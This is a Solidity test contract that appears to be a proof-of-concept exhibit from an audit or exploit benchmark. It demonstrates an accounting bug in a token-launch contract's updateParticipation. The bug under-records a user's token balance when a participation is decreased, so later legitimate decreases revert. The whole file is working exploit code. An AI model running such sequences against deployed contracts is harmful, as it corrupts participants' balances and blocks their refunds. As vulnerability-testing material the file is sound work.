// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_175_L10_r2 is ExhibitHarness {
    function _createGroup() private {
        // Normal launch-group configuration: 2 currency units per token.
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 2e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);
    }

    function _makePartReq(bytes32 partId, uint256 tokenAmount)
        private
        view
        returns (ParticipationRequest memory)
    {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _makeUpdateReq(bytes32 prevId, bytes32 newId, uint256 tokenAmount)
        private
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _createGroup();

        // Attacker participates with 1000 tokens (pays 2000 currency).
        bytes32 p1 = keccak256("p1");
        ParticipationRequest memory req = _makePartReq(p1, 1000e18);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();

        // Probe 1: legitimate decrease to 900 tokens must succeed.
        bytes32 p2 = keccak256("p2");
        UpdateParticipationRequest memory u1 = _makeUpdateReq(p1, p2, 900e18);
        bytes memory sig1 = _signRequest(abi.encode(u1));
        vm.prank(user1);
        bool okBefore = _probe("update", address(launch), abi.encodeCall(launch.updateParticipation, (u1, sig1)));
        assertTrue(okBefore, "probe1 failed");

        // Attack: decrease to 800 tokens. Bug subtracts refundCurrencyAmount (2x token delta)
        // from userTokenAmount, under-recording the user's token balance.
        bytes32 p3 = keccak256("p3");
        UpdateParticipationRequest memory u2 = _makeUpdateReq(p2, p3, 800e18);
        bytes memory sig2 = _signRequest(abi.encode(u2));
        vm.prank(user1);
        launch.updateParticipation(u2, sig2);

        // Probe 2: fresh legitimate decrease to 700 tokens (>= min 500) must now revert.
        bytes32 p4 = keccak256("p4");
        UpdateParticipationRequest memory u3 = _makeUpdateReq(p3, p4, 700e18);
        bytes memory sig3 = _signRequest(abi.encode(u3));
        vm.prank(user1);
        bool okAfter = _probe("update", address(launch), abi.encodeCall(launch.updateParticipation, (u3, sig3)));
        assertFalse(okAfter, "probe2 should revert");
    }
}
